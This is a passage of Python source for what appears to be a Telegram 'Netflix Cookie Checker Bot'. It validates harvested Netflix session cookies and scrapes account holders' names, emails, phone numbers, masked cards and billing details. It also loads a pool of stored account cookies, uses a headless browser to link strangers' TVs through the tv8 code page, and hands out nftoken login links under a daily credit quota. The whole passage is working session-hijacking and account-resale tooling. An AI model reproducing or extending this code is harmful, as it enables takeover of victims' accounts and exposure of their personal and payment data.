        return decode_text(m.group(1)) if m else None

    name = find(r'"accountOwnerName"\s*:\s*"([^"]+)"') or find(r'"firstName"\s*:\s*"([^"]+)"')
    plan_raw = find(r'localizedPlanName.{1,50}?value":"([^"]+)"') or find(r'"planName"\s*:\s*"([^"]+)"')
    plan = plan_raw or None
    country = (
        find(r'"countryOfSignup"\s*:\s*"([^"]+)"')
        or find(r'"countryCode"\s*:\s*"([^"]+)"')
        or find(r'"currentCountry"\s*:\s*"([^"]+)"')
    )
    email = (
        find(r'"emailAddress"\s*:\s*"([^"]+)"')
        or find(r'"email"\s*:\s*"([^"]+)"')
        or find(r'"loginId"\s*:\s*"([^"]+)"')
    )
    member_since = find(r'"memberSince":"([^"]+)"')
    next_billing = (
        find(r'"nextBillingDate":\{[^}]*"date":"([^T"]+)"')
        or find(r'"nextBilling"[^}]*"value":"([^"]+)"')
    )
    plan_price = (
        find(r'"planPrice":\{"fieldType":"String","value":"([^"]+)"')
        or find(r'"formattedPlanPrice"\s*:\s*"([^"]+)"')
    )
    payment = (
        find(r'"paymentMethod":\{"fieldType":"String","value":"([^"]+)"')
        or find(r'"paymentMethodType"\s*:\s*"([^"]+)"')
    )
    card = (
        find(r'"paymentCardDisplayString"\s*:\s*"([^"]+)"')
        or find(r'"displayText"\s*:\s*"([^"]+)"')
    )
    phone = (
        find(r'"phoneNumberDigits":\{[^}]*"value":"([^"]+)"')
        or find(r'"phoneNumber"\s*:\s*"([^"]+)"')
    )
    phone_ver = "Yes" if re.search(r'"isVerified":true', txt) else "No" if re.search(r'"isVerified":false', txt) else None
    quality = (
        find(r'"videoQuality":\{"fieldType":"String","value":"([^"]+)"')
        or find(r'"maxVideoQuality"\s*:\s*"([^"]+)"')
    )
    streams = (
        find(r'"maxStreams":\{"fieldType":"Numeric","value":([0-9]+)')
        or find(r'"maxStreams"\s*:\s*"?([0-9]+)"?')
    )
    hold = "Yes" if re.search(r'"isUserOnHold":true', txt) else "No" if re.search(r'"isUserOnHold":false', txt) else None
    extra = "Yes" if re.search(r'"showExtraMemberSection":\{"fieldType":"Boolean","value":true', txt) else "No" if re.search(r'"showExtraMemberSection"', txt) else None
    email_ver = "Yes" if re.search(r'"emailVerified"\s*:\s*true', txt) else "No" if re.search(r'"emailVerified"\s*:\s*false', txt) else None
    guid = find(r'"userGuid":\s*"([^"]+)"') or find(r'"ownerGuid":\s*"([^"]+)"')

    status_match = re.search(r'"membershipStatus":\s*"([^"]+)"', txt)
    ms = status_match.group(1) if status_match else None

    is_prem = ms == "CURRENT_MEMBER" if ms else bool(plan and "free" not in str(plan).lower())

    profiles: list = []
    try:
        rp = session.get("https://www.netflix.com/ManageProfiles", timeout=15, verify=False)
        if rp.status_code == 200:
            profiles += re.findall(r'"profileName"\s*:\s*"([^"]+)"', rp.text or "")
            if not profiles:
                profiles += re.findall(r'"displayName"\s*:\s*"([^"]+)"', rp.text or "")
            if not profiles:
                profiles += re.findall(r'"name"\s*:\s*"([^"]+)"', rp.text or "")
    except Exception:
        pass

    def decode_profile_name(name):
       try:
          name = codecs.decode(name, "unicode_escape")
       except Exception:
          pass
       return html.unescape(name)

    profiles_str = (
      ", ".join(decode_profile_name(_scrub_text(p)) for p in profiles)
      if profiles else None
   )

    return {
        "ok": True,
        "premium": str(is_prem),
        "name": name or "Unknown",
        "country": country or "Unknown",
        "plan": plan or "Unknown",
        "plan_price": plan_price or "Unknown",
        "member_since": member_since or "Unknown",
        "next_billing": next_billing or "Unknown",
        "payment_method": payment or "Unknown",
        "masked_card": card or "Unknown",
        "phone": phone or "Unknown",
        "phone_verified": phone_ver or "Unknown",
        "video_quality": quality or "Unknown",
        "max_streams": streams or "Unknown",
        "on_payment_hold": hold or "Unknown",
        "extra_member": extra or "Unknown",
        "email_verified": email_ver or "Unknown",
        "email": email or "Unknown",
        "profiles": profiles_str or "Unknown",
        "user_guid": guid or "Unknown",
        "membership_status": ms or "Unknown",
    }

def _load_internal_cookies():
    """Carga las cookies internas y devuelve una aleatoria con NetflixId y SecureNetflixId"""
    try:
        with open('internal_cookies.txt', 'r') as f:
            content = f.read()
        blocks = re.split(r'\[|\]', content)[1:]
        valid_blocks = []
        for block in blocks:
            if not block.strip():
                continue
            lines = block.strip().split('\n')
            netflix_id = None
            secure_netflix_id = None
            for line in lines:
                if line.startswith('NetflixId='):
                    netflix_id = line.split('=', 1)[1].strip()
                elif line.startswith('SecureNetflixId='):
                    secure_netflix_id = line.split('=', 1)[1].strip()
            
            if netflix_id and secure_netflix_id:
                valid_blocks.append(block.strip())
        
        if not valid_blocks:
            return None
            
        return random.choice(valid_blocks)

    except FileNotFoundError:
        return None

def _load_internal_cookies_list():
    """Carga todas las cookies válidas para Playwright"""
    try:
        with open('internal_cookies.txt', 'r') as f:
            content = f.read()
        blocks = re.split(r'\[|\]', content)[1:]
        valid_blocks = []
        for block in blocks:
            if not block.strip():
                continue
            lines = block.strip().split('\n')
            netflix_id = None
            secure_netflix_id = None
            for line in lines:
                if line.startswith('NetflixId='):
                    netflix_id = line.split('=', 1)[1].strip()
                elif line.startswith('SecureNetflixId='):
                    secure_netflix_id = line.split('=', 1)[1].strip()
            
            if netflix_id and secure_netflix_id:
                valid_blocks.append(block.strip())
        return valid_blocks
    except FileNotFoundError:
        return []

async def handle_tv_code(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        user_id = update.effective_user.id
        
        # 1. Verificar Spam PRIMERO
        record_message_time(user_id)
        if check_spam(user_id):
            status = update_spam_status(user_id)
            if status == "banned":
                await update.message.reply_text("🔇 Spam detectado. Silenciado por 30 minutos.")
                return
            elif status.startswith("⚠️"):
                await update.message.reply_text(status)

        # 2. Verificar Privacidad (Filtro Sordo)
        if update.effective_chat and update.effective_chat.type == "private" and user_id != CREATOR_ID:
            return

        # 3. Verificar Créditos
        used = get_user_credits(user_id)
        if used >= 10:
            await update.message.reply_text("🛑 Tienes 0 créditos restantes hoy. Vuelve mañana.")
            return

        text = update.message.text or ""
        code_match = re.search(r'(\d{8})', text)
        
        if not code_match:
            await update.message.reply_text("Por favor envía solo el código de 8 dígitos.")
            return
            
        tv_code = code_match.group(1)
        logger.info(f"📺 User {user_id} sent TV code: {tv_code}")

        msg_loading = await update.message.reply_text("🔄 Conectando tu TV... Esto puede tardar unos segundos.")

        all_cookies = _load_internal_cookies_list()
        if not all_cookies:
            await msg_loading.edit_text("❌ No hay cookies internas disponibles.")
            return

        selected_cookie_str = random.choice(all_cookies)
        
        # Preparar cookies para Playwright
        cookie_dict = {}
        for item in selected_cookie_str.split(';'):
            if '=' in item:
                k, v = item.strip().split('=', 1)
                cookie_dict[k] = v

        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True)
            context_browser = await browser.new_context()
            
            # Añadir las cookies extraídas
            for k, v in cookie_dict.items():
                try:
                    await context_browser.add_cookie({
                        "name": k,
                        "value": v,
                        "domain": ".netflix.com",
                        "path": "/"
                    })
                except Exception as e:
                    logger.warning(f"Cookiе {k} skipped: {e}")

            page = await context_browser.new_page()
            
            # 1. Ir a la página de TV8
            await page.goto("https://www.netflix.com/tv8", timeout=60000)
            
            try:
                inputs = await page.query_selector_all('input[type="text"][maxlength="8"]')
                
                if not inputs:
                    raise Exception("No se encontró el campo de código en la página TV8")
                
                code_input = inputs[0]
                await code_input.fill(tv_code)
                
                connect_btn = await page.query_selector('button:has-text("Connect"), button:has-text("Conectar"), button:has-text("Confirm")')
                
                if not connect_btn:
                    connect_btn = await page.query_selector('button:not([disabled]):visible')
                    
                if connect_btn:
                    await connect_btn.click()
                    
                    await asyncio.sleep(10)
                    
                    ok, detail, nftoken = _generate_nftoken(selected_cookie_str)
                    
                    if ok and nftoken:
                        final_link = f"https://www.netflix.com/tv8?nftoken={nftoken}"
                        await msg_loading.edit_text(
                            f"✅ ¡Tu TV está conectada!\n\n"
                            f"He ingresado el código {tv_code} automáticamente.\n\n"
                            f"Abre este enlace en tu navegador:\n"
                            f"<a href=\"{final_link}\">Abrir Netflix TV</a>\n\n"
                            f"Debería aparecer directamente en tu pantalla.\n\n"
                            f"🍿<b>QUÉ LO DISFRUTES MUCHO! 😎</b>",
                            parse_mode="HTML"
                        )
                    else:
                        await msg_loading.edit_text(f"✅ Código enviado, pero falló generar el enlace final: {detail}")
                        
                else:
                    raise Exception("No se encontró el botón de conectar")

            except Exception as e:
                await page.screenshot(path=f"debug_tv_{user_id}.png")
                await msg_loading.edit_text(f"❌ Error automático: {str(e)}\n\nTe he guardado una captura de pantalla si necesitas reportarlo.")

        await browser.close()

    except Exception as e:
        logger.error(f"Error general handle_tv_code: {e}")
        if update.message:
            await update.message.reply_text(f"❌ Error interno: {str(e)}")

# --- HANDLERSLERS ---

def run_bot_in_thread():
    """Run bot in a separate thread with signal handling disabled"""
    global application

    logger.info("=" * 60)
    logger.info("🤖 NETFLIX COOKIE CHECKER BOT")
    logger.info("=" * 60)

    if not BOT_TOKEN:
        logger.error("❌ BOT_TOKEN not set!")
        return

    try:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)

        logger.info("✅ Event loop created")
        logger.info("🏗️ Building application...")

        application = ApplicationBuilder().token(BOT_TOKEN).build()

        logger.info("✅ Application built successfully")
        logger.info("📌 Adding handlers...")

        application.add_handler(CommandHandler("start", start))
        application.add_handler(CommandHandler("help", help_command))
        application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_cookie_text))
        application.add_handler(CallbackQueryHandler(button_handler))

        logger.info("✅ Handlers registered")
        logger.info("🚀 Starting polling...\n")

        loop.run_until_complete(
            application.run_polling(
                allowed_updates=Update.ALL_TYPES,
                stop_signals=()
            )
        )

    except Exception as e:
        logger.error(f"❌ Bot error: {e}", exc_info=True)
        application = None
    finally:
        try:
            loop.close()
        except:
            pass
        logger.info("🛑 Bot stopped")


@app_flask.route("/", methods=["GET"])
def index():
    bot_status = "🟢 Running" if application else "🔴 Stopped"
    accounts = get_all_accounts_from_db()

    table_rows = ""
    if accounts:
        for acc in accounts:
            acc_id, acc_id_val, acc_status = acc
            status_color = "#d4edda" if acc_status == 'Active' else "#f8d7da"
            table_rows += f"<tr style='background-color:{status_color};'><td>{acc_id}</td><td>{acc_id_val[:10]}...</td><td>{acc_status}</td></tr>\n"
    else:
        table_rows = "<tr><td colspan='3'>No hay cuentas guardadas aún.</td></tr>"

    return f"""
    <html>
        <head>
            <title>Netflix Cookie Checker Bot</title>
            <style>
                body {{ font-family: Arial; margin: 40px; background-color: #f5f5f5; }}
                .container {{ background: white; padding: 30px; border-radius: 10px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); max-width: 800px; margin: auto; }}
                .status {{ padding: 20px; border-radius: 5px; margin: 20px 0; }}
                .running {{ background-color: #d4edda; color: #155724; }}
                .stopped {{ background-color: #f8d7da; color: #721c24; }}
                h1 {{ color: #333; text-align: center; }}
                a {{ color: #007bff; text-decoration: none; }}
                a:hover {{ text-decoration: underline; }}
                table {{ width: 100%; border-collapse: collapse; margin-top: 20px; }}
                th, td {{ padding: 10px; border: 1px solid #ddd; text-align: left; }}
                th {{ background-color: #f2f2f2; }}
            </style>
        </head>
        <body>
            <div class="container">
                <h1>✅ Netflix Cookie Checker Bot</h1>
                <div class="status {'running' if application else 'stopped'}">
                    <p><b>Bot Status:</b> {bot_status}</p>
                    <p><b>BOT_TOKEN:</b> {'✅ Set' if BOT_TOKEN else '❌ Not Set'}</p>
                    <p><b>BOT_link: <a href="https://t.me/Cook2linkbot">Redirect</a></b></p>
                    <p><b>Port:</b> {PORT}</p>
                </div>

                <h3>📂 Mis Cuentas Guardadas (Base de Datos)</h3>
                <table>
                    <thead>
                        <tr>
                            <th>ID</th>
                            <th>Netflix ID</th>
                            <th>Estado</th>
                        </tr>
                    </thead>
                    <tbody>
                        {table_rows}
                    </tbody>
                </table>

                <hr>
                <p style="text-align:center"><a href="/health">Check Health</a></p>
            </div>
        </body>
    </html>
    """, 200


@app_flask.route("/health", methods=["GET"])
def health():
    status = "healthy" if application else "unhealthy"
    return {
        "status": status,
        "bot_running": application is not None,
        "bot_token_set": bool(BOT_TOKEN),
        "timestamp": time.time()
    }, 200 if application else 503


if __name__ == "__main__":
    logger.info(f"\n📌 PORT: {PORT}")
    logger.info(f"📌 BOT_TOKEN: {'✅ SET' if BOT_TOKEN else '❌ NOT SET'}\n")

    if not BOT_TOKEN:
        logger.error("❌ BOT_TOKEN environment variable is not set!")
        sys.exit(1)

    bot_thread = Thread(target=run_bot_in_thread, daemon=False)
    bot_thread.start()

    time.sleep(5)

    logger.info(f"🚀 Starting Flask server on port {PORT}\n")

    try:
        app_flask.run(host="0.0.0.0", port=PORT, debug=False, use_reloader=False, threaded=True)
    except KeyboardInterrupt:
        logger.info("🛑 Keyboard interrupt")
        sys.exit(0)

